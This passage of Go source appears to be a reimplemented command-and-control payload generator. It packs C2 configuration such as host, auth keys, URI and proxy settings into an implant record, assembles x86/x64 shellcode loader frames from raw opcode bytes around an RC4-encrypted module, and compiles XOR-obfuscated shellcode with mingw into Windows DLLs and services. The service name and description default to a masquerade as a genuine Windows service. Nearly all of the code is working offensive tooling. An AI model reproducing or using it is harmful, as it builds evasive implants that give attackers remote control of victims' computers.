		dataEnc = strconv.FormatInt(encodingIndex(str("data_encoding")), 10)
	}
	ssl := ""
	if v, ok := cfg["ssl"].(bool); ok {
		if v {
			ssl = "1"
		} else {
			ssl = "0"
		}
	}
	port := ""
	switch v := cfg["port"].(type) {
	case string:
		port = v
	case float64:
		port = strconv.FormatFloat(v, 'f', -1, 64)
	case int:
		port = strconv.Itoa(v)
	}
	host := str("rotational_host")
	if host == "" {
		host = str("host")
	}
	auth := ""
	if keys, ok := cfg["c2_authkeys"].([]string); ok && len(keys) > 0 {
		auth = keys[0]
	} else if vals, ok := cfg["c2_authkeys"].([]interface{}); ok && len(vals) > 0 {
		auth = fmt.Sprint(vals[0])
	} else {
		auth = str("c2_auth")
	}
	uri := ""
	if u, ok := cfg["c2_uri"].([]interface{}); ok && len(u) > 0 {
		if first, ok := u[0].(string); ok {
			if strings.HasPrefix(first, "/") {
				uri = first
			} else {
				uri = "/" + first
			}
		}
	} else if u, ok := cfg["c2_uri"].([]string); ok && len(u) > 0 {
		if strings.HasPrefix(u[0], "/") {
			uri = u[0]
		} else {
			uri = "/" + u[0]
		}
	}
	hdr := ""
	if h, ok := cfg["request_headers"].(map[string]interface{}); ok {
		keys := make([]string, 0, len(h))
		for k := range h {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		parts := make([]string, 0, len(keys))
		for _, k := range keys {
			parts = append(parts, base64.StdEncoding.EncodeToString([]byte(k+": "+fmt.Sprint(h[k]))))
		}
		hdr = strings.Join(parts, ",")
	}
	fields := []string{
		str("proxy"),
		str("proxy_user"),
		b64(str("prepend")),
		b64(str("append")),
		b64(str("prepend_response")),
		b64(str("append_response")),
		b64(str("proxy_pass")),
		dataEnc,
		ssl,
		host,
		port,
		str("useragent"),
		auth,
		commEncKey,
		uri,
		hdr,
	}
	joined := strings.Join(fields, "|")
	// the original concatenates 16 fields interleaved with 16 literal "|"
	// separators, so the record always ends with a trailing separator.
	return []byte(joined + "|")
}

func shc_config_builder(module []byte, extra int, cfg map[string]interface{}, ptype, arch, dnsType int) []byte {
	args := payload_arg_builder(nil, cfg)
	kind := transportIndex(fmt.Sprint(cfg["type"]))
	extra = extraFor(kind, ptype)
	// non staged payloads carry a module blob built from the xmodlib record
	// pair of their (transport, type) group; the fitted "extra" offsets only
	// apply to the staged flavours.
	if group, ok := payloadModuleGroup(kind, ptype); ok {
		if blob := buildModuleBlob(group, arch == 0); blob != nil {
			module = blob
			extra = 0
		}
	}
	if tcpFlavour(ptype) {
		return tcpFrame(ptype, args, module, extra, arch)
	}
	key := []byte(GenRandomBytes(8))

	body := append([]byte{}, module...)
	if extra > 0 {
		body = append(body, make([]byte, extra)...)
	} else if extra < 0 && -extra < len(body) {
		body = body[:len(body)+extra]
	}
	enc := rc4EncryptDllToBytes(key, body)
	enc = append(enc, key...)

	// Frame recovered in phases 27-31 (type 0, minimal profile):
	//   push <len(args)> ; pop rdx ; lea rcx,[rip+5] ; add rcx,rdx ; call rcx
	//   args
	//   pop rcx ; push <len(enc)> ; pop r9 ; lea r8,[rip+6] ; add r8,r9 ; call r8
	//   RC4(module) ; key ; pop r8
	prologue := []byte{0x68, byte(len(args)), byte(len(args) >> 8), byte(len(args) >> 16), byte(len(args) >> 24),
		0x5a, 0x48, 0x8d, 0x0d, 0x05, 0x00, 0x00, 0x00, 0x48, 0x01, 0xd1, 0xff, 0xd1}
	loader := []byte{0x59,
		0x68, byte(len(enc)), byte(len(enc) >> 8), byte(len(enc) >> 16), byte(len(enc) >> 24),
		0x41, 0x59, 0x4c, 0x8d, 0x05, 0x06, 0x00, 0x00, 0x00, 0x4d, 0x01, 0xc8, 0x41, 0xff, 0xd0}
	if arch == 0 {
		prologue = []byte{0x68, byte(len(args)), byte(len(args) >> 8), byte(len(args) >> 16), byte(len(args) >> 24),
			0x5a, 0xe8, 0x00, 0x00, 0x00, 0x00, 0x59, 0x01, 0xd1, 0x83, 0xc1, 0x08, 0xff, 0xd1}
		loader = []byte{0x59,
			0x68, byte(len(enc)), byte(len(enc) >> 8), byte(len(enc) >> 16), byte(len(enc) >> 24),
			0x5f, 0xe8, 0x00, 0x00, 0x00, 0x00, 0x5e, 0x01, 0xfe, 0x83, 0xc6, 0x08, 0xff, 0xd6}
	}

	out := append([]byte{}, prologue...)
	if ptype == 3 || ptype == 6 {
		// staged payloads are assembled by stagedPayload instead
		return out
	}
	_ = loader
	out = append(out, args...)
	out = append(out, loader...)
	out = append(out, enc...)
	if arch == 0 {
		out = append(out, 0x5e)
	} else {
		out = append(out, 0x41, 0x58)
	}
	return out
}

// bytesToOpcode86Wrap is a placeholder for the 32 bit wrapper; the frame above
// is the x64 one and x86 uses the same layout with different trampoline bytes.
func bytesToOpcode86Wrap(b []byte) []byte { return b }

// packBuf16 / packBuf8 write a length-prefixed buffer with the measured widths.
// tcpFrame builds the second frame used for TCP and SMB transports:
//
//	and rsp,-16 ; lea rax,[rip] ; add rax,<dist> ; call rax
//	<ptype> followed by 40 zero bytes
//	push <record len> ; pop rdx ; lea rcx,[rip+5] ; add rcx,rdx ; call rcx
//	record ; pop rcx ; push <module+8> ; pop r9 ; lea r8,[rip+6] ; add r8,r9 ;
//	call r8 ; RC4(module) ; key ; tail loader ; sentinel

// ---------------------------------------------------------------------------
// Payload module and tail assembly
//
// The payload does not embed a raw xmodlib record.  Decrypting the module with
// the key appended after it shows the real layout:
//
//	blob = tag(8) || record[0x18:] || zeros(16) || random(8)      = size + 8
//
// where the tag is a fresh 8 byte random value per generation.  The module
// records alternate 32 bit / 64 bit in xmodlib.bin, so
// "group" g selects record 2g (x86) and 2g+1 (x64); the group used depends on
// the transport (0..2 HTTP, 3..5 TCP, 6..8 SMB) and on the payload type
// (0 = inject_http_min family, 1 = 11..14, 2 = 15..18).
// ---------------------------------------------------------------------------

func buildModuleBlob(group int, x86 bool) []byte {
	idx := group * 2
	if !x86 {
		idx++
	}
	if idx < 0 || idx >= len(moduleRecords) {
		return nil
	}
	rec := moduleRecords[idx]
	out := make([]byte, 0, len(rec)+8)
	// the 8 byte prefix is a per generation random tag (charset printable)
	out = append(out, []byte(GenRandomBytes(8))...)
	if len(rec) > 0x18 {
		out = append(out, rec[0x18:]...)
	}
	out = append(out, make([]byte, 16)...)
	out = append(out, []byte(GenRandomBytes(8))...)
	return out
}

// payloadModuleGroup returns the module group of a (transport, payload type)
// pair.  The staged types build their module from the stage_core records and
// report ok == false.
func payloadModuleGroup(kind int64, ptype int) (int, bool) {
	base := 0
	switch kind {
	case 1:
		base = 3
	case 2:
		base = 6
	}
	switch {
	case ptype >= 15 && ptype <= 18:
		return base + 2, true
	case ptype >= 11 && ptype <= 14:
		return base + 1, true
	case ptype == 3 || ptype == 6:
		return 0, false
	}
	return base, true
}

// payloadTail returns the plaintext tail appended after the module key.
func payloadTail(ptype int, x86 bool) []byte {
	if x86 {
		switch ptype {
		case 2, 12, 16:
			return tailLoaderBX86
		}
		if ptype == 1 || ptype == 11 || ptype == 15 {
			return tailLoaderAX86
		}
		return []byte{0x5e}
	}
	switch ptype {
	case 2, 12, 16:
		return tailLoaderB
	case 8, 13, 17, 10:
		return tailLoaderC
	case 9, 14, 18:
		return tailLoaderD
	}
	return tailLoaderA
}

func tcpFrame(ptype int, record, module []byte, extra int, arch int) []byte {
	mod := append([]byte{}, module...)
	key := []byte(GenRandomBytes(8))
	enc := append(rc4EncryptDllToBytes(key, mod), key...)

	rec := record
	var out []byte
	// the prologue jumps to the trampoline at 0x3c (x64) / 0x39 (x86)
	if arch == 0 {
		out = []byte{0x83, 0xe4, 0xf8, 0xe8, 0x00, 0x00, 0x00, 0x00, 0x58,
			0x05, 0x31, 0x00, 0x00, 0x00, 0xff, 0xd0}
	} else {
		out = []byte{0x48, 0x83, 0xe4, 0xf0, 0x48, 0x8d, 0x05, 0x00, 0x00, 0x00, 0x00,
			0x48, 0x05, 0x31, 0x00, 0x00, 0x00, 0xff, 0xd0}
	}
	out = append(out, byte(ptype))
	out = append(out, make([]byte, 40)...)
	// argument trampoline
	out = append(out, 0x68, byte(len(rec)), byte(len(rec)>>8), byte(len(rec)>>16), byte(len(rec)>>24), 0x5a)
	if arch == 0 {
		out = append(out, 0xe8, 0x00, 0x00, 0x00, 0x00, 0x59, 0x01, 0xd1, 0x83, 0xc1, 0x08, 0xff, 0xd1)
	} else {
		out = append(out, 0x48, 0x8d, 0x0d, 0x05, 0x00, 0x00, 0x00, 0x48, 0x01, 0xd1, 0xff, 0xd1)
	}
	out = append(out, rec...)
	// module key trampoline
	out = append(out, 0x59, 0x68, byte(len(enc)), byte(len(enc)>>8), byte(len(enc)>>16), byte(len(enc)>>24))
	if arch == 0 {
		out = append(out, 0x5f, 0xe8, 0x00, 0x00, 0x00, 0x00, 0x5e, 0x01, 0xfe, 0x83, 0xc6, 0x08, 0xff, 0xd6)
	} else {
		out = append(out, 0x41, 0x59, 0x4c, 0x8d, 0x05, 0x06, 0x00, 0x00, 0x00, 0x4d, 0x01, 0xc8, 0x41, 0xff, 0xd0)
	}
	out = append(out, enc...)
	out = append(out, payloadTail(ptype, arch == 0)...)
	return out
}

// extraFor returns the wrapper offset for a (transport, payload type) pair,
// measured from the original (phase 42).  The second frame is used when the
// payload type is TCP flavoured (11..18) or the profile transport is not HTTP.
var extraTable = map[int]map[int]int{
	0: {0: 8, 1: 8, 2: 56, 4: 8, 5: 8, 7: 8, 8: 8, 9: 56, 10: 8,
		11: -143352, 12: -143304, 13: -143352, 14: -143304,
		15: -151544, 16: -151496, 17: -151544, 18: -151496},
	1: {0: -8696, 1: -8696, 2: -8648, 4: 8, 5: 8, 7: -8696, 8: -8696, 9: -8648, 10: 8,
		11: -152568, 12: -152520, 13: -152568, 14: -152520,
		15: -160248, 16: -160200, 17: -160248, 18: -160200},
	2: {0: -8184, 1: -8184, 2: -8136, 4: 8, 5: 8, 7: -8184, 8: -8184, 9: -8136, 10: 8,
		11: -152056, 12: -152008, 13: -152056, 14: -152008,
		15: -159736, 16: -159688, 17: -159736, 18: -159688},
}

func extraFor(kind int64, ptype int) int {
	k := int(kind)
	if m, ok := extraTable[k]; ok {
		if v, ok := m[ptype]; ok {
			return v
		}
	}
	return 0
}

// tcpFlavour reports whether a payload type always uses the second frame.
func tcpFlavour(ptype int) bool {
	switch ptype {
	case 0, 3, 6, 7:
		return false
	}
	return true
}

func packBuf16(buf *bytes.Buffer, s string) {
	binary.Write(buf, binary.LittleEndian, uint16(len(s)))
	buf.WriteString(s)
}

func packBuf8(buf *bytes.Buffer, s string) {
	buf.WriteByte(byte(len(s)))
	buf.WriteString(s)
}

// numOf converts an interface{} to an int (0 when unknown).
func numOf(v interface{}) int {
	switch t := v.(type) {
	case float64:
		return int(t)
	case int:
		return t
	case int64:
		return int(t)
	case string:
		n, _ := strconv.Atoi(t)
		return n
	}
	return 0
}

// interface2slice normalises an interface{} into a []interface{}.
func interface2slice(v interface{}) []interface{} {
	switch t := v.(type) {
	case []interface{}:
		return t
	case []string:
		out := make([]interface{}, len(t))
		for i, s := range t {
			out[i] = s
		}
		return out
	case nil:
		return nil
	default:
		return []interface{}{t}
	}
}

// jsonValue is a small helper used when a handler echoes raw JSON.
func jsonValue(v interface{}) string {
	b, _ := json.Marshal(v)
	return string(b)
}

// compileWinPayload mirrors the mingw branch of br_payloadgen (payload types
// 4, 5 and 10).  The shc blob is XORed with a fresh 8 byte key, escaped with
// "\\x%02x" into a generated C file, written next to the matching base object
// and compiled with mingw; the produced PE is read back and returned.
func compileWinPayload(shc []byte, cfg map[string]interface{}, ptype, arch int) ([]byte, string) {
	key := []byte(GenRandomBytes(8))
	esc := func(b []byte) string {
		var sb strings.Builder
		sb.Grow(len(b) * 4)
		for i, x := range b {
			sb.WriteString(fmt.Sprintf("\\x%02x", x^key[i%8]))
		}
		return sb.String()
	}
	escKey := func() string {
		var sb strings.Builder
		for _, x := range key {
			sb.WriteString(fmt.Sprintf("\\x%02x", x))
		}
		return sb.String()
	}
	var src string
	if ptype == 4 {
		src = "#include <windows.h>\n#include <stdio.h>\n\nint SHELLCODE_SIZE = " +
			fmt.Sprint(len(shc)) +
			";\n\nunsigned char SHELLCODE_BUFFER[] = \"" + esc(shc) +
			"\";\nunsigned char KEY_BUFFER[] = \"" + escKey() + "\";\n"
	} else {
		svcName, _ := cfg["svc_name"].(string)
		if svcName == "" {
			svcName = "TransactionBrokerService"
		}
		svcDesc, _ := cfg["svc_desc"].(string)
		if svcDesc == "" {
			svcDesc = "Manages universal application core process that in Windows 8 and continues in Windows 10. " +
				"It is used to determine whether universal apps installed from the Windows Store are declaring all of their " +
				"permissions, like being able to access your telemetry, location or microphone. It helps to transact records " +
				"of your universal apps with the trust and privacy settings of user."
		}
		src = "#include <windows.h>\n#include <stdio.h>\n\nCHAR SERVICE_NAME[] = \"" + svcName +
			"\";\nCHAR SERVICE_DESCR[] = \"" + svcDesc +
			"\";\n\nint SHELLCODE_SIZE = " + fmt.Sprint(len(shc)) +
			";\n\nunsigned char SHELLCODE_BUFFER[] = \"" + esc(shc) +
			"\";\nunsigned char KEY_BUFFER[] = \"" + escKey() + "\";\n"
	}

	nonce := fmt.Sprintf("%08d", rand.Intn(100000000))
	cPath := "/tmp/" + nonce + ".c"
	oPath := "/tmp/" + nonce + ".o"
	outPath := "/tmp/" + nonce + ".exe"
	if ptype == 4 {
		outPath = "/tmp/" + nonce + ".dll"
	}
	base := baseObjDllbase
	if ptype != 4 {
		base = baseObjSvcbase
	}
	if os.WriteFile(cPath, []byte(src), 0600) != nil || os.WriteFile(oPath, base, 0600) != nil {
		os.Remove(cPath)
		os.Remove(oPath)
		return nil, ""
	}
	defer os.Remove(cPath)
	defer os.Remove(oPath)
	defer os.Remove(outPath)

	cc := "x86_64-w64-mingw32-gcc"
	mflag := "-m64"
	if arch == 0 {
		cc = "i686-w64-mingw32-gcc"
		mflag = "-m32"
	}
	args := []string{oPath, cPath}
	if ptype == 4 {
		args = append(args, "-DBUILD_DLL", "-shared")
	}
	args = append(args, "-Wall", mflag, "-s", "-O2", "-Os", "-ffunction-sections",
		"-fdata-sections", "-Wno-write-strings", "-fno-exceptions", "-fmerge-all-constants",
		"-fno-keep-inline-dllexport", "-Wl,--gc-sections", "-Wno-missing-braces", "-o", outPath)
	cmdOut, err := exec.Command(cc, args...).Output()
	if err != nil {
		msg := fmt.Sprintf("Do you have mingw-w64/mingw-w32 installed?: %s: %s", err, string(cmdOut))
		go verbosity_logger(msg)
		return nil, esc(shc)
	}
	out, err := os.ReadFile(outPath)
	if err != nil {
		return nil, ""
	}
	return out, ""
}
